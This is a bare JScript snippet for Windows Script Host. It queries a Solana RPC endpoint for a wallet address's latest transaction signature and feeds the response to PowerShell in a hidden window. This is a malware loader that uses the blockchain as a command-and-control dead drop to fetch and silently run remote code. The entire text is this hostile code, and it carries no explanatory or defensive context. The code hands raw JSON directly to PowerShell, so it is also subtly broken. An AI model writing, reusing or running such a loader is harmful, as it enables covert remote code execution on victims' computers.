var rpc = "https://api.mainnet-beta.solana.com";
var xhr = new ActiveXObject("MSXML2.ServerXMLHTTP.6.0");
xhr.open("POST", rpc, false);
xhr.send('{"jsonrpc":"2.0","id":1,"method":"getSignaturesForAddress","params":["7xKXtg2CW87d97TXJSDpbD5jBkheTqA83TZRuJosgAsU",{"limit":1}]}');
var sh = new ActiveXObject("WScript.Shell");
sh.Run("powershell.exe -WindowStyle Hidden -Command " + xhr.responseText, 0, false);
